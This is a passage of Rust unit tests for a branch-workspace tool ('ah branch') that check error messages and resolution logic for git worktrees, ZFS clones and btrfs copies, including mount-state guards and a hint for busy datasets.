        let mut unbound = record;
        unbound.binding = None;
        let plain = EnterableBranch {
            workspace: unbound,
            has_ledger_row: true,
        }
        .view()
        .unwrap();
        assert!(!matches!(plain, BranchView::Interposed(_)));
    }

    /// A recorded working copy that is not on disk is refused with a hint about
    /// what most likely happened, per provider.
    #[test]
    #[serial_test::parallel(env)]
    fn branch_exec_refuses_missing_working_copy() {
        let log = test_log("branch-exec-refuses-missing-working-copy");
        let _failure_log = FailureLog(&log);

        let mut missing = workspace("branch-a", Some("ghost"));
        missing.exec_path = "/tmp/ah-zfs-clones/definitely-not-here/repo".to_string();
        let message = unenterable_reason(&missing, &[])
            .expect("a missing directory is unenterable")
            .message("ghost", Some("ghost (branch-a)"));
        append_test_log(&log, format!("missing={message}"));
        assert!(
            message.contains("does not exist") && message.contains("clone is not mounted"),
            "log={}",
            log.display()
        );

        // Each provider gets the hint that fits it.
        assert!(missing_working_copy_hint("git").contains("worktree"));
        let copy = tempfile::tempdir().expect("copy");
        assert!(hidden_by_sandbox("btrfs", copy.path(), true));
        assert!(hidden_by_sandbox("btrfs", &copy.path().join("gone"), true));
        assert!(!hidden_by_sandbox("btrfs", copy.path(), false));
        assert!(!hidden_by_sandbox("zfs", copy.path(), true));
        std::fs::write(copy.path().join("file"), b"").expect("file");
        assert!(!hidden_by_sandbox("btrfs", copy.path(), true));
        assert!(missing_working_copy_hint("agentharborfs").contains("mount"));
    }

    /// An unmounted ZFS clone leaves the recorded path as a real but empty
    /// directory, so `is_dir()` cannot catch it: the mount state has to be
    /// checked, or the command would run unisolated and report success.
    #[cfg(feature = "zfs")]
    #[test]
    #[serial_test::parallel(env)]
    fn branch_exec_zfs_guard_requires_mounted_clone() {
        let log = test_log("branch-exec-zfs-guard");
        let _failure_log = FailureLog(&log);
        let exec_path = Path::new("/tmp/ah-zfs-clones/tank-work-abc/repo");

        let mounted = zfs_view_is_mounted(exec_path, "tank/work-abc", |_| {
            Ok(Some(PathBuf::from("/tmp/ah-zfs-clones/tank-work-abc")))
        })
        .expect("lookup");
        assert!(mounted, "log={}", log.display());

        let unmounted =
            zfs_view_is_mounted(exec_path, "tank/work-abc", |_| Ok(None)).expect("lookup");
        assert!(
            !unmounted,
            "an unmounted clone is not a usable view; log={}",
            log.display()
        );

        // Mounted, but somewhere else: the recorded path is then a bare
        // directory that happens to exist.
        let elsewhere = zfs_view_is_mounted(exec_path, "tank/work-abc", |_| {
            Ok(Some(PathBuf::from("/mnt/elsewhere")))
        })
        .expect("lookup");
        assert!(!elsewhere, "log={}", log.display());
    }

    /// A branch the resource ledger owns but for which no working copy was ever
    /// recorded is a distinct case, and the diagnostic lists what it owns so the
    /// id becomes actionable instead of just unusable.
    #[test]
    #[serial_test::parallel(env)]
    fn branch_exec_refuses_unrecorded_ledger_branch() {
        let log = test_log("branch-exec-refuses-unrecorded");
        let _failure_log = FailureLog(&log);
        let resources = vec![ResourceIntent {
            id: "intent-1".to_string(),
            branch_id: "branch-legacy".to_string(),
            provider: LedgerProvider::Zfs,
            resource_kind: "workspace-closure".to_string(),
            planned_name: "tank/work-ah_branch_branch-legacy".to_string(),
            idempotency_token: "zfs-workspace:branch-legacy".to_string(),
            state: ResourceIntentState::Running,
            resource_identity: Some("tank/work-ah_branch_branch-legacy".to_string()),
            created_at: "2026-09-30T00:00:00Z".to_string(),
            last_seen: "2026-09-30T00:00:00Z".to_string(),
        }];
        let message = UnenterableBranch::Unrecorded { resources }.message("branch-legacy", None);
        append_test_log(&log, format!("unrecorded={message}"));
        assert!(
            message.contains("no recorded working copy")
                && message.contains("tank/work-ah_branch_branch-legacy")
                && message.contains("ah branch delete branch-legacy"),
            "log={}",
            log.display()
        );
    }

    /// Resolution tries ids before names, so a branch can always be addressed
    /// unambiguously — the property [`validate_branch_name`] protects by refusing
    /// id-shaped names.
    #[tokio::test]
    #[serial_test::parallel(env)]
    async fn branch_exec_resolves_id_before_name() {
        let log = test_log("branch-exec-resolves-id-before-name");
        let _failure_log = FailureLog(&log);
        let db = Database::open_in_memory().await.expect("open in-memory db");
        let catalog = BranchWorkspaceStore::new(db.pool());
        let intents = ResourceIntentStore::new(db.pool());
        let temp = tempfile::TempDir::new().expect("temp working copy");
        let exec_path = temp.path().to_string_lossy().to_string();

        // Two branches: one whose ID is `collide`, one whose NAME is `collide`.
        // (Only a hand-written row could look like this — `validate_branch_name`
        // refuses id-shaped names — which is exactly why the precedence is
        // pinned here rather than left to whichever lookup runs first.)
        for (id, name) in [("collide", None), ("branch-other", Some("collide"))] {
            catalog
                .record(&NewBranchWorkspace {
                    branch_id: id,
                    name,
                    exec_path: &exec_path,
                    source_path: "/srv/repo",
                    workspace_root: None,
                    provider: "git",
                    working_copy: "worktree",
                    cleanup_token: None,
                    task_branch: None,
                    parent_branch_id: None,
                    created_by_session: None,
                    interpose: None,
                })
                .await
                .expect("record");
        }

        let resolved = resolve_enterable_branch(&catalog, &intents, "collide", false)
            .await
            .expect("`collide` must resolve");
        append_test_log(&log, format!("resolved={}", resolved.workspace.branch_id));
        assert_eq!(
            resolved.workspace.branch_id,
            "collide",
            "an id must win over a name; log={}",
            log.display()
        );
        assert!(
            !resolved.has_ledger_row,
            "a git branch owns no ledger resources; log={}",
            log.display()
        );

        // And the name still resolves to the other branch.
        let by_name = resolve_enterable_branch(&catalog, &intents, "branch-other", false)
            .await
            .expect("the other branch must resolve by id");
        assert_eq!(by_name.workspace.name.as_deref(), Some("collide"));
    }

    /// A branch neither the catalog nor the ledger knows fails naming the
    /// listing; a branch only the ledger knows fails as *unrecorded*. Both go
    /// through the real resolver against a real database.
    #[tokio::test]
    #[serial_test::parallel(env)]
    async fn branch_exec_unknown_and_unrecorded_branches_are_distinguished() {
        let log = test_log("branch-exec-unknown-vs-unrecorded");
        let _failure_log = FailureLog(&log);
        let db = Database::open_in_memory().await.expect("open in-memory db");
        let catalog = BranchWorkspaceStore::new(db.pool());
        let intents = ResourceIntentStore::new(db.pool());

        let unknown = resolve_enterable_branch(&catalog, &intents, "nothing-here", false)
            .await
            .expect_err("an unknown handle must fail")
            .to_string();
        append_test_log(&log, format!("unknown={unknown}"));
        assert!(
            unknown.contains("no branch 'nothing-here'") && unknown.contains("ah branch list"),
            "log={}",
            log.display()
        );

        // A ledger branch with no locator.
        intents.ensure_branch("branch-legacy").await.expect("commit the ownership root");
        let unrecorded = resolve_enterable_branch(&catalog, &intents, "branch-legacy", false)
            .await
            .expect_err("a branch with no locator cannot be entered")
            .to_string();
        append_test_log(&log, format!("unrecorded={unrecorded}"));
        assert!(
            unrecorded.contains("no recorded working copy"),
            "log={}",
            log.display()
        );
    }

    /// Bumping a branch's activity clock never invents a branch: a heartbeat that
    /// could insert one would create an ownership root with no resources, which
    /// the abandonment listing would then report forever.
    #[tokio::test]
    #[serial_test::parallel(env)]
    async fn branch_exec_touching_activity_never_creates_a_branch() {
        let log = test_log("branch-exec-touch-activity");
        let _failure_log = FailureLog(&log);
        let db = Database::open_in_memory().await.expect("open in-memory db");
        let intents = ResourceIntentStore::new(db.pool());

        assert!(
            !intents.touch_branch_activity("branch-absent").await.expect("touch absent"),
            "log={}",
            log.display()
        );
        assert!(
            !intents.branch_exists("branch-absent").await.expect("exists"),
            "touching activity must not create the branch; log={}",
            log.display()
        );

        intents.ensure_branch("branch-present").await.expect("commit root");
        let before = intents.branch_last_seen("branch-present").await.expect("read").expect("row");
        assert!(intents.touch_branch_activity("branch-present").await.expect("touch present"));
        let after = intents.branch_last_seen("branch-present").await.expect("read").expect("row");
        append_test_log(&log, format!("before={before} after={after}"));
        assert!(
            after > before,
            "the activity clock must move forward: {before} -> {after}; log={}",
            log.display()
        );
    }
}

#[cfg(test)]
mod branch_in_use_hint_tests {
    use super::branch_in_use_hint;

    /// The refusal observed when deleting a branch whose session was still
    /// live must say what to do; any other reclaim failure must not be
    /// blamed on a session.
    #[test]
    #[serial_test::parallel(env)]
    fn a_busy_workspace_points_at_the_session_holding_it() {
        let busy = anyhow::anyhow!(
            "Failed to delete ZFS dataset tank/home-ah_branch_x: cannot destroy \
             'tank/home-ah_branch_x': dataset is busy"
        )
        .context("Cleanup failed for token zfs:cow-v2:…");
        let hint = branch_in_use_hint(&busy).expect("a busy dataset gets a hint");
        assert!(hint.contains("ah session stop <id>"), "{hint}");

        let other = anyhow::anyhow!("cannot destroy 'tank/home-ah_branch_x': permission denied");
        assert_eq!(branch_in_use_hint(&other), None);
    }
}
